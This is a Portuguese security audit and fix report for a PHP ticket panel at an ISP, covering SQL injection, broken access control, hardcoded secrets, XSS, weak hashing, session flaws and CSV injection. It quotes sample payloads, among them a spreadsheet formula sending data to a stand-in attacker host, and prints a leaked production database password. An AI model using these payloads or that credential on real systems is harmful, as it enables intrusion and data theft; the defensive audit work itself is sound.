# RELATORIO — LEB-100-A

## Resumo

Sistema PHP 8 + mysqli do Painel de Chamados (NetX ISP). A superfície pública é pequena
(7 funções em `lib.php`, 4 rotas em `index.php`), mas a implementação concentra falhas
graves de segurança: SQL injection na busca, ausência total da regra de visibilidade
(cliente lê chamados de outros), segredos de produção embutidos no código, XSS refletido
e hash de senha MD5 sem salt. Também há falhas de robustez/desempenho (divisão por zero
na média de SLA, N+1 queries, arquivo temporário de exportação previsível e injeção de
fórmulas no CSV).

Foram corrigidos os 12 achados abaixo sem alterar nomes/assinaturas das funções públicas,
rotas, parâmetros GET, estrutura HTML da tabela, rótulos de status ou o formato do CSV.
As únicas mudanças estruturais foram a ampliação da coluna `usuarios.senha` para permitir
hash moderno e a retirada dos segredos do código (passam a vir de variáveis de ambiente).

## Achados

### F1 — SQL injection no filtro de busca (critica, confiança 100)

**Onde:** `code/lib.php:82` (chamada a partir de `code/index.php:72`).

**Mecanismo:** `listarChamados()` concatena diretamente o valor recebido em
`$busca` dentro do `LIKE`:

```php
$sql .= " WHERE titulo LIKE '%" . $busca . "%'";
```

`index.php` entrega `$_GET['busca']` sem validação. O payload `' OR '1'='1` transforma
o filtro em tautologia e devolve todos os chamados; com `UNION SELECT` é possível ler
outras tabelas (por exemplo `usuarios.senha`), além de ataques booleanos/baseados em
tempo. O erro de sintaxe de um payload inválido também vira exceção mysqli e pode
derrubar a requisição com stack trace se `display_errors` estiver ligado.

**Impacto:** qualquer usuário autenticado (inclusive cliente) pode exfiltrar dados de
todos os chamados e da tabela de usuários; a falha também serve de base para DoS por
erros repetidos.

**Correção:** `listarChamados()` agora usa `prepare()` + `bind_param('s', $termo)` com
`LIKE ?`, preservando a semântica de `%`/`_` no termo de busca. O mesmo padrão foi
aplicado em `verChamado()` e `tecnicoNome()`. A listagem passou a buscar o técnico por
`LEFT JOIN`, sem consulta por linha.

### F2 — Regra de visibilidade ausente: cliente acessa chamados de outros (alta, confiança 100)

**Onde:** `code/index.php:44-96` (exportação, detalhe e listagem).

**Mecanismo:** `index.php` carrega `$uid` e `$papel` nas linhas 38-39, mas nunca os usa
para autorizar leitura. `listarChamados()` devolve `SELECT *` de todos os chamados;
`?ver=<id>` chama `verChamado()` para qualquer ID; `?export=csv` chama `exportarCsv()`,
que exporta tudo. Na prática, `ana` (cliente) vê em `?ver=103` o chamado de `bruno` e
recebe os 5 chamados no CSV, violando explicitamente a regra do `manifest.md`.

**Impacto:** vazamento de título, descrição, técnico e tempos de SLA de chamados de
outros clientes; enumeração de IDs; violação de privacidade/LGPD e do contrato de
produto.

**Correção:** na listagem, clientes recebem apenas itens cujo `usuario_id` é o da sessão
(técnicos continuam vendo tudo); no detalhe, chamado de terceiro responde
“Chamado nao encontrado” para cliente; na exportação, clientes usam a nova
`exportarCsvDoUsuario($db, $uid)`, enquanto técnicos continuam usando `exportarCsv()`
(que permanece exportando todos, para a rotina noturna externa). As assinaturas públicas
foram preservadas.

### F3 — Credenciais de produção e chave SMTP embutidas no código (alta, confiança 100)

**Onde:** `code/config.php:12` e `code/config.php:15`.

**Mecanismo:** a senha do banco de produção (`N3tX@2013!prod`) e a chave
`SMTP_API_KEY` estão como literais no fonte. Qualquer acesso ao repositório, pacote,
backup ou histórico expõe ambos os segredos. O fallback da senha ainda faz o sistema
usar silenciosamente a credencial vazada quando a variável de ambiente não existe.

**Impacto:** acesso direto ao MySQL de produção (leitura/alteração de chamados e
usuários) e uso da conta de e-mail transacional por terceiros. As credenciais devem ser
consideradas comprometidas e rotacionadas.

**Correção:** os literais foram removidos. `DB_PASS`, `SMTP_API_KEY` e também
`EXPORT_DIR` agora vêm de `getenv()`, com fallback vazio (ou caminho padrão no caso de
`EXPORT_DIR`). O deploy precisa injetar essas variáveis no ambiente do PHP.

### F4 — XSS refletido no parâmetro `busca` (alta, confiança 100)

**Onde:** `code/index.php:79` e `code/index.php:82`.

**Mecanismo:** `$busca` vem de `$_GET['busca']` e é ecoado sem escape tanto no atributo
`value` do formulário quanto no texto “Resultados para”. O payload
`"><script>alert(1)</script>` quebra o atributo e executa JavaScript no domínio do
painel. Antes desta correção o cookie de sessão também não era `HttpOnly`, o que tornava
o roubo de sessão via XSS imediato.

**Impacto:** execução de script em nome da vítima, leitura/alteração do que está na tela,
requisições autenticadas, phishing e exfiltração de dados; o ataque é entregue por link
(`index.php?busca=...`).

**Correção:** `$busca` é escapado uma única vez com
`htmlspecialchars($busca, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8')` antes das duas saídas.
Os demais campos já eram escapados.

### F5 — Senhas com MD5 sem salt e comparação direta no SQL (alta, confiança 100)

**Onde:** `code/lib.php:15-16`; coluna em `code/schema.sql:7`; dados em `code/seed.sql`.

**Mecanismo:** `autenticar()` calcula `md5($senha)` e compara com a coluna `senha`
(`CHAR(32)`). MD5 é rápido e sem salt: um dump do banco permite ataque de dicionário e
rainbow tables em massa, e dois usuários com a mesma senha têm o mesmo hash. O próprio
`seed.sql` usa MD5. Esse dump é viabilizado pela F1/F3.

**Impacto:** recuperação em massa de senhas; credential stuffing em outros sistemas;
comprometimento das contas do painel.

**Correção:** `autenticar()` agora usa `password_verify()` e `password_hash()` com
`PASSWORD_DEFAULT`. Hashes legados de 32 caracteres hexadecimais continuam aceitos uma
vez (com `hash_equals`) e são regravados como bcrypt no login bem-sucedido. A coluna
passou a `VARCHAR(255)` para caber o novo hash; se a coluna antiga ainda existir em
produção, a falha de atualização é tolerada e o login continua com MD5 até a migração.
O `seed.sql` foi mantido com MD5 de propósito, para validar exatamente esse caminho de
compatibilidade.

### F6 — Sessão sem regeneração no login e cookie sem HttpOnly/SameSite/Secure (media, confiança 95)

**Onde:** `code/index.php:15-27`.

**Mecanismo:** `session_start()` usava os parâmetros padrão do PHP e o ID de sessão era
mantido após o login. Se um atacante consegue fixar/plantar um `PHPSESSID` conhecido
(cookie injection, subdomínio, XSS), o login da vítima autentica a sessão do atacante
(session fixation). O cookie também era legível por JavaScript e enviado em requisições
cross-site.

**Impacto:** sequestro de sessão, ações autenticadas em nome da vítima e redução da
proteção contra CSRF.

**Correção:** o cookie agora é `HttpOnly`, `SameSite=Lax` e `Secure` quando a requisição
é HTTPS; `session.use_strict_mode` foi ligado e `session_regenerate_id(true)` é chamado
no login bem-sucedido.

### F7 — Injeção de fórmulas no CSV exportado (media, confiança 90)

**Onde:** `code/lib.php:138-144`.

**Mecanismo:** `titulo` e o nome do técnico são gravados com `fputcsv()` sem neutralizar
valores que começam com `=`, `+`, `-`, `@`, TAB ou CR/LF. Ao abrir o CSV no Excel/
LibreOffice, um título como `=HYPERLINK("http://atacante/..."&A1)` ou uma fórmula DDE é
interpretada e executada no contexto do operador. Os títulos vêm de chamados criados
por clientes.

**Impacto:** execução de fórmulas/links no computador do operador que abre a exportação,
exfiltração de dados e phishing (CSV injection).

**Correção:** `campoCsv()` prefixa um apóstrofo apenas em valores com mais de um
caractere que começam com um desses caracteres. O placeholder `-` de técnico ausente e
os títulos normais permanecem inalterados. Cabeçalho, ordem e colunas do CSV foram
preservados.

### F8 — Exportação grava em arquivo temporário fixo e previsível (media, confiança 90)

**Onde:** `code/lib.php:125-150`.

**Mecanismo:** `exportarCsv()` abre sempre `EXPORT_DIR . '/chamados.csv'` com `fopen` em
modo escrita. Um processo local pode pré-criar um symlink nesse caminho e fazer o PHP
sobrescrever um arquivo arbitrário com as permissões do usuário web. Requisições
concorrentes disputam o mesmo arquivo (uma pode ler conteúdo parcial ou sobrescrever a
outra). Se o diretório não existe ou não é gravável, `fopen` retorna `false` e a função
retorna sem corpo e sem erro — o download chega vazio (comportamento observado no
ambiente de teste, onde `/var/www/painel/tmp` não existia).

**Impacto:** escrita arbitrária de arquivo como usuário do servidor web, corrupção/
vazamento de exportações concorrentes e falha silenciosa do contrato do CSV.

**Correção:** a exportação agora escreve diretamente em `php://output` com `fputcsv`,
sem arquivo temporário, e o cabeçalho exato é emitido explicitamente. A consulta usa
`LEFT JOIN` (elimina o N+1) e aceita filtro opcional por usuário para a rota de cliente.

### F9 — Divisão por zero em `mediaResposta` (media, confiança 100)

**Onde:** `code/lib.php:116`.

**Mecanismo:** o código soma os `minutos_resposta` e divide por `$qtd`, que começa em
zero. Se não houver nenhum chamado com tempo de resposta (banco novo, tabela vazia,
todos os SLAs nulos), `$soma / $qtd` lança `DivisionByZeroError` no PHP 8. O erro não é
tratado em `index.php`, derrubando a listagem inteira com HTTP 500. Confirmei o
comportamento executando a função com todos os valores nulos.

**Impacto:** indisponibilidade do painel em estados de dados legítimos/operacionais;
scripts externos que chamam `mediaResposta()` também quebram.

**Correção:** a média passou a ser calculada por `AVG(minutos_resposta)` no SQL, com
retorno `0.0` quando o resultado é `NULL`. O tipo de retorno `float` foi preservado e o
teste com todos os valores nulos agora exibe “0 min”.

### F10 — N+1 consultas para buscar o nome do técnico (media, confiança 100)

**Onde:** `code/lib.php:89` (listagem) e `code/lib.php:137` (exportação).

**Mecanismo:** para cada chamado retornado, `listarChamados()` chama `tecnicoNome()`,
que faz um novo `SELECT` em `usuarios`; a exportação repete o padrão. Com N chamados são
N+1 idas ao banco por página/exportação. Em uma base com milhares de chamados isso
multiplica latência, conexões e carga no MySQL.

**Impacto:** lentidão crescente com o volume, risco de timeout na listagem/exportação e
uso desnecessário do banco.

**Correção:** listagem e exportação agora fazem um único `LEFT JOIN usuarios` com
`COALESCE(u.nome, '-') AS tecnico_nome`; `tecnicoNome()` foi mantida e parametrizada
para não quebrar outros consumidores.

### F11 — IDs concatenados em SQL em `tecnicoNome` e `verChamado` (baixa, confiança 85)

**Onde:** `code/lib.php:69` (`tecnicoNome`) e `code/lib.php:100` (`verChamado`).

**Mecanismo:** as consultas montam `WHERE id = ` concatenando o parâmetro. Hoje os
parâmetros são `?int` e os chamadores fazem cast para inteiro, então o PHP rejeita
strings não numéricas e não há caminho de injeção conhecido. A segurança, porém, depende
apenas dessa declaração de tipo/cast; qualquer mudança futura de assinatura ou de
chamador reabre a injeção.

**Impacto:** risco latente de SQL injection (defesa em profundidade), sem exploração
direta pelas assinaturas atuais.

**Correção:** ambas as funções usam `prepare()` + `bind_param('i', ...)`, mantendo as
assinaturas públicas intactas.

### F12 — Parâmetros GET/POST sem validação de tipo causam TypeError/500 (baixa, confiança 95)

**Onde:** `code/index.php:22`, `code/index.php:53` e `code/index.php:72`.

**Mecanismo:** no PHP 8, enviar `login[]=ana` faz `$_POST['login']` ser array e
`autenticar(string ...)` lançar `TypeError`; `busca[]=x` faz o mesmo em
`listarChamados(string $busca)`; `ver[]=101` é convertido de forma insegura. Cada
requisição gera HTTP 500 e, se `display_errors` estiver ativo, pode expor stack trace e
detalhes internos (a exceção mysqli apareceu nos testes de baseline).

**Impacto:** erros 500 triviais de disparar e possível vazamento de informação interna.

**Correção:** `login`, `senha` e `busca` são aceitos somente se `is_string()` (senão
viram string vazia); `ver` só é convertido se `is_scalar()`; `papel` da sessão tem
fallback seguro para `cliente`. Parâmetros malformados agora viram “sem resultado” em
vez de erro fatal.

## Decisões (o que não mudei e por quê)

- **`formatarStatus` para valores fora de 1–3:** o `else` continua devolvendo
  `"Resolvido"`. O contrato só define 1, 2 e 3; alterar o fallback mudaria um rótulo
  consumido pelo relatório gerencial sem regra de negócio documentada. A correção
  correta seria uma constraint/validação na origem, não inventar um novo rótulo.
- **`rotuloPrioridade`:** mantive exatamente os limiares e textos atuais, incluindo
  prioridade 4 com SLA dentro do prazo devolvendo `"Alto - dentro do SLA"` e prioridade
  3 atrasada devolvendo `"Alto - atrasado"`. O manifesto não especifica a regra de SLA
  em detalhe; mudar isso seria alterar comportamento de negócio sem base contratual.
- **Rate limiting / bloqueio por tentativas de login:** não implementado. Exigiria
  armazenamento compartilhado e decisão operacional (limite, janela, desbloqueio), e
  mudaria o fluxo de autenticação. O risco de força bruta permanece e deve ser tratado
  em infraestrutura/WAF ou em uma evolução específica.
- **Token CSRF no formulário de login:** não adicionado. A única ação pós-login é criar
  sessão; o risco residual é login CSRF, e exigir token quebraria automações/clientes
  que hoje postam `login`/`senha` diretamente. `SameSite=Lax` reduz a superfície.
- **Média de SLA por cliente:** `mediaResposta()` continua sendo a média global. O
  contrato a define como indicador do topo do painel e a rotina gerencial externa a
  consome; a regra de visibilidade fala de chamados, não de agregados. Restringir a
  média por usuário exigiria nova função/parâmetro e decisão de produto.
- **`seed.sql` com MD5:** mantido para que o caminho de migração transparente de hashes
  legados seja exercitado nos testes. O hash é atualizado para bcrypt no primeiro login
  válido; uma base de produção deve aplicar
  `ALTER TABLE usuarios MODIFY senha VARCHAR(255) NOT NULL;` para habilitar a gravação.
- **`EXPORT_DIR` e `tecnicoNome`:** mantidos por compatibilidade. A exportação não usa
  mais `EXPORT_DIR`, mas scripts externos podem incluir `config.php` e referenciar a
  constante; `tecnicoNome()` deixou de ser usada internamente, mas pode ser chamada por
  outros arquivos do ISP.
- **Stack e camada de dados:** mysqli, schema relacional, rotas, HTML e assinaturas
  públicas foram preservados. Não houve reescrita.

## Verificação

Testado com PHP 8.4 e MariaDB 11.8, sobre `schema.sql` + `seed.sql`, via CLI e servidor
HTTP:

- login de `ana` (legado MD5) migra o hash para bcrypt (32 → 60 caracteres) e o segundo
  login funciona; senha errada é rejeitada;
- `ana` vê apenas 101/102/105, `?ver=103` responde “Chamado nao encontrado” e o CSV tem
  apenas seus 3 chamados, com cabeçalho exato `ID,Titulo,Status,Tecnico,Aberto em` e IDs
  crescentes; `carla` (técnica) vê os 5 e exporta os 5;
- busca normal continua filtrando; busca `' OR '1'='1` não retorna linhas; payload de
  XSS é exibido escapado;
- com todos os `minutos_resposta` nulos, a listagem mostra `0 min` em vez de 500;
- título `=2+2` é exportado como `'=2+2`;
- `php -l` sem erros em todos os arquivos PHP.
